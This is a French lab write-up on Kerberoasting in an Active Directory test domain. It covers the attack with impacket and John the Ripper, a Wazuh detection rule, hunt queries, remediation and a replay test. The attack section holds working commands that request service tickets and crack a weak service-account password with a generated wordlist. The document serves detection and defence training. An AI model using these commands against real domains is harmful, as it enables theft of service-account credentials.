# Kerberoasting — T1558.003

**Statut :** ✅ bouclé — Attaque ✅ · Détection ✅ · Chasse ✅ · Remédiation ✅ · Rejeu ✅ (13/12/2026)

Avec un simple compte du domaine, l'attaquant demande un **ticket de service** (TGS) pour chaque compte utilisateur qui possède un SPN. Le DC le lui délivre sans vérification particulière : c'est le fonctionnement normal de Kerberos. Ce ticket est chiffré avec le mot de passe du compte de service, que l'attaquant casse ensuite hors ligne. Point clé défensif : le 4769 de l'attaque est intercepté par une règle native de **niveau 0**, et une règle custom accrochée au mauvais parent ne voit jamais rien.

```
Kali : impacket-GetUserSPNs lab.local/j.dupont:… -request
   → requête LDAP : comptes avec SPN → svc_mssql
   → TGS-REQ pour MSSQL/dc01.lab.local:1433
   → DC01 délivre un ticket chiffré en RC4 + Event 4769 (ticketEncryptionType 0x17)
   → agent Wazuh → manager (… 60103 → 60106 → 92651 → règle 100101) → dashboard
```

## Environnement

| Élément | Valeur |
|---|---|
| Cible | `svc_mssql`, SPN `MSSQL/dc01.lab.local:1433`, mot de passe faible `Summer2024!` |
| Point de départ | `j.dupont` : utilisateur standard dont le mot de passe a été volé (phishing simulé) |
| Attaquant | Kali Linux `192.168.56.109`, Impacket v0.14.0, John the Ripper |
| Journal source | Security, Event **4769** (sous-catégorie « Opérations de ticket du service Kerberos ») |
| Wazuh | manager 4.9.2 `wazuh-lab` (`192.168.56.11`), agent `DC01` (ID 001) |

**MITRE ATT&CK :** Credential Access · Steal or Forge Kerberos Tickets: Kerberoasting (`T1558.003`)

---

## 1. Attaque

### 1.1 Récupérer le ticket

```bash
impacket-GetUserSPNs lab.local/j.dupont:'Bienvenue2024!' -dc-ip 192.168.56.110 -request -outputfile kerberoast.txt
cat kerberoast.txt
```

![SPN listé et ticket récupéré](assets/01-attaque-getuserspns-hash.png)

Le hash commence par `$krb5tgs$23$` : le `23` indique un ticket chiffré en **RC4**.

### 1.2 Le casser hors ligne

Les mots de passe d'entreprise suivent souvent le modèle « saison + année + caractère spécial ». Une liste de 112 candidats suffit :

```bash
for s in Spring Summer Autumn Winter Printemps Ete Automne Hiver; do for y in 2020 2021 2022 2023 2024 2025 2026; do echo "${s}${y}"; echo "${s}${y}"'!'; done; done > saisons.txt
john --format=krb5tgs --wordlist=saisons.txt kerberoast.txt
```

![Mot de passe cassé en moins d'une seconde](assets/02-hash-casse.png)

Résultat : `Summer2024!`, trouvé en moins d'une seconde. Le DC ne voit rien de cette étape : tout se passe sur la machine de l'attaquant.

---

## 2. Détection

### 2.1 La signature dans l'Event 4769

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4769} -MaxEvents 100 |
  ?{$_.Message -match "svc_mssql"} | select -First 1 | fl Message
```

![4769 de l'attaque](assets/04-event-4769-attaque.png)

| Champ | Usage normal | Kerberoasting |
|---|---|---|
| `Nom du service` | compte machine (`DC01$`) ou `krbtgt` | **compte utilisateur** avec SPN (`svc_mssql`) |
| `Type de chiffrement du ticket` | `0x12` (AES256) | **`0x17`** (RC4) |
| `Adresse du client` | `::1` (le DC lui-même) | `::ffff:192.168.56.109` (Kali) |

### 2.2 Règle custom

Dans `/var/ossec/etc/rules/local_rules.xml` sur le manager (copie dans [`../../detections/local_rules.xml`](../../detections/local_rules.xml)) :

```xml
<rule id="100101" level="12">
  <if_sid>60106, 92651</if_sid>
  <field name="win.system.eventID">^4769$</field>
  <field name="win.eventdata.ticketEncryptionType">^0x17$</field>
  <field name="win.eventdata.serviceName" type="pcre2" negate="yes">\$$|^krbtgt$</field>
  <description>Kerberoasting detecte : ticket RC4 demande pour $(win.eventdata.serviceName) par $(win.eventdata.targetUserName) [T1558.003]</description>
  <mitre>
    <id>T1558.003</id>
  </mitre>
</rule>
```

Les réglages :
- `ticketEncryptionType 0x17` → l'attaque obtient un ticket RC4, plus rapide à casser.
- `serviceName` en `negate` → on exclut les comptes machine (nom finissant par `$`) et `krbtgt`, pour ne garder que les comptes de service utilisateur, les seuls kerberoastables.
- `if_sid 60106, 92651` → le point délicat, détaillé ci-dessous.

### 2.3 Pourquoi deux parents

Le 4769 est traité par la règle native `60106` (« Windows Logon Success »). Mais `60106` a une enfant, **`92651`**, de niveau 0, qui capte tout event dont l'adresse client est une IPv4 distante :

```
60103  Security, audit réussi
 └── 60106  4624, 4769 …                         niveau 3
      ├── 92651  adresse IPv4 distante            niveau 0  ← capte le 4769 venant de Kali
      │    └── 100101  Kerberoasting              ← doit être ici pour une attaque distante
      └── 100101  Kerberoasting                   ← et ici pour une demande locale
```

Wazuh descend dans la première enfant qui correspond et n'évalue pas ses sœurs. Accrochée seulement à `60106`, la règle n'était jamais atteinte : le 4769 de Kali s'arrêtait dans `92651`, au niveau 0, sans alerte. Avec `<if_sid>60106, 92651</if_sid>`, elle est évaluée dans les deux cas.

Validation avant redémarrage :

```bash
sudo /var/ossec/bin/wazuh-analysisd -t
sudo systemctl restart wazuh-manager
```

### 2.4 Validation

```bash
sudo grep '"id":"100101"' /var/ossec/logs/alerts/alerts.json | tail -1
```

```json
"rule": {"level": 12, "id": "100101",
  "description": "Kerberoasting detecte : ticket RC4 demande pour svc_mssql par j.dupont@LAB.LOCAL [T1558.003]",
  "mitre": {"id": ["T1558.003"], "tactic": ["Credential Access"], "technique": ["Kerberoasting"]}}
"agent": {"id": "001", "name": "DC01", "ip": "192.168.56.110"}
```

Dashboard **Threat Hunting**, filtre `rule.id:100101` : alertes **niveau 12**, technique **Kerberoasting** dans la vue MITRE.

![Alertes 100101 dans Wazuh](assets/05-alerte-wazuh-rule100101.png)

### 2.5 Démo

De l'attaque à l'alerte, en une prise. Cliquer sur l'aperçu pour ouvrir la vidéo.

[![Kerberoasting — attaque puis alerte Wazuh](assets/demo-kerberoasting-detection.gif)](assets/demo-kerberoasting-detection.mp4)

---

## 3. Chasse

### 3.1 Quels comptes sont kerberoastables ?

Tout compte utilisateur qui possède un SPN :

```powershell
Get-ADUser -Filter 'ServicePrincipalName -like "*"' -Properties ServicePrincipalName, PasswordLastSet, msDS-SupportedEncryptionTypes |
  Select-Object SamAccountName, ServicePrincipalName, PasswordLastSet, msDS-SupportedEncryptionTypes
```

![Comptes avec SPN](assets/06-chasse-comptes-spn.png)

Lecture :
- **`svc_mssql`** est le seul compte de service exposé. Son `msDS-SupportedEncryptionTypes` est **vide** : il accepte le RC4, d'où le `0x17`.
- **`krbtgt`** possède toujours un SPN (`kadmin/changepw`) ; ce n'est pas une cible de Kerberoasting.
- `PasswordLastSet` : un mot de passe de compte de service jamais renouvelé est la cible idéale.

### 3.2 Qui a déjà demandé des tickets RC4 pour ces comptes ?

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4769} |
  ?{$_.Properties[5].Value -eq 23 -and $_.Properties[2].Value -notmatch '\$$|^krbtgt$'} |
  select @{n='Demandeur';e={$_.Properties[0].Value}},
         @{n='Service';e={$_.Properties[2].Value}},
         @{n='IP';e={$_.Properties[6].Value}} |
  group Demandeur,Service,IP | select Count,Name
```

![Historique des 4769 RC4](assets/07-chasse-historique-4769.png)

**6 demandes** de tickets RC4 pour `svc_mssql`, toutes par `j.dupont`, toutes depuis Kali. La chasse désigne à la fois le compte à protéger (`svc_mssql`) et le compte compromis à examiner (`j.dupont`).

---

## 4. Remédiation

Il n'y a pas d'option à décocher : tout utilisateur du domaine a le droit de demander un ticket de service. On agit sur ce qui rend le ticket exploitable.

```powershell
$pw = -join ((33..126) | Get-Random -Count 30 | % {[char]$_})
Set-ADAccountPassword -Identity svc_mssql -Reset -NewPassword (ConvertTo-SecureString $pw -AsPlainText -Force)
Set-ADUser svc_mssql -Replace @{'msDS-SupportedEncryptionTypes'=24}
```

![Mot de passe renouvelé et RC4 désactivé](assets/08-remediation-svc-mssql.png)

| | Avant | Après |
|---|---|---|
| Mot de passe | `Summer2024!` (modèle saison + année) | 30 caractères aléatoires |
| Chiffrement accepté | RC4 + AES (`msDS-SupportedEncryptionTypes` vide) | AES uniquement (`24` = AES128 + AES256) |
| Ticket obtenu par l'attaquant | RC4, cassé en moins d'une seconde | AES256, hors de portée d'une liste ou d'un masque |

**Pourquoi ça corrige :** l'attaquant obtient toujours un ticket, mais il est chiffré avec une clé dérivée d'un mot de passe aléatoire de 30 caractères. Aucune liste de mots de passe ne le contient, et l'AES est bien plus lent à attaquer que le RC4.

**En production, on ajouterait :**
- un **gMSA** (Group Managed Service Account) : Windows génère et renouvelle lui-même un mot de passe de 120 caractères, que personne ne connaît ;
- le **changement du mot de passe de `j.dupont`**, identifié comme compromis par la chasse ;
- la **désactivation du RC4** à l'échelle du domaine, par GPO, une fois les applications anciennes vérifiées.

---

## 5. Rejeu

La même commande qu'à l'étape 1 :

```bash
impacket-GetUserSPNs lab.local/j.dupont:'Bienvenue2024!' -dc-ip 192.168.56.110 -request -outputfile kerberoast.txt
john --wordlist=saisons.txt kerberoast.txt
```

![Ticket AES, plus de cassage](assets/09-rejeu-ticket-aes-non-casse.png)

- Le ticket est maintenant **`$krb5tgs$18$`**, c'est-à-dire en AES256, et non plus en RC4.
- John, qui avait cassé le ticket RC4 en moins d'une seconde, ne peut plus le traiter (« No password hashes loaded »).
- Une tentative avec hashcat (mode `19700`, AES) n'a pas pu tourner : la VM Kali (2 Go de RAM) manque de mémoire. L'efficacité repose donc sur les deux changements de l'étape 4 : plus de RC4, et un mot de passe aléatoire de 30 caractères.

Côté SIEM, aucune nouvelle alerte `100101` après la remédiation (16:17) : le ticket n'est plus en RC4.

![Aucune alerte après la remédiation](assets/10-rejeu-aucune-alerte.png)

✅ **Preuve d'efficacité** : le ticket obtenu n'est plus cassable avec la méthode qui avait fonctionné avant la remédiation.

---

## Problèmes rencontrés

| Symptôme | Cause | Solution |
|---|---|---|
| Aucune alerte, même pas la règle native `60106` | la règle native `92651` (niveau 0) capte tout 4769 venant d'une IPv4 distante | `<if_sid>60106, 92651</if_sid>` |
| Attaque lancée, aucun 4769 dans les archives | l'agent du DC est resté déconnecté plusieurs minutes après chaque `restart` du manager ; les attaques tombaient dans cette fenêtre | vérifier « Agent is now online » dans `ossec.log` de l'agent avant d'attaquer |
| `dquote>` en générant la liste de mots de passe | dans zsh, `!` entre guillemets doubles déclenche l'historique | mettre le `!` entre guillemets simples |
| hashcat : `No OpenCL … platform found` | pas de GPU ni d'OpenCL dans la VM | John the Ripper sur le processeur ; PoCL pour hashcat |
| hashcat AES : `Not enough allocatable device memory` | Kali n'a que 2 Go de RAM | non contourné, documenté à l'étape 5 |
| Kali : `No route to host` en pleine attaque | DC ralenti par le manque de ressources de l'hôte | coupure passagère, relancer l'attaque |

## Limites et suite

- **Kerberoasting en AES** : la règle 100101 ne voit que le RC4. Un attaquant qui demande un ticket AES passe dessous. Pistes : alerter sur un volume anormal de 4769 vers des comptes utilisateur depuis une même machine, ou créer un **compte leurre** avec un SPN que personne n'utilise : toute demande de ticket pour lui est suspecte, quel que soit le chiffrement.
- **Compte compromis** : le scénario part d'un mot de passe utilisateur volé. La règle ne dit rien de ce vol initial, à détecter ailleurs (connexions inhabituelles de `j.dupont`).
- **Cassage AES non démontré** : faute de mémoire sur Kali, la tentative de cassage du ticket AES n'a pas été menée jusqu'au bout.
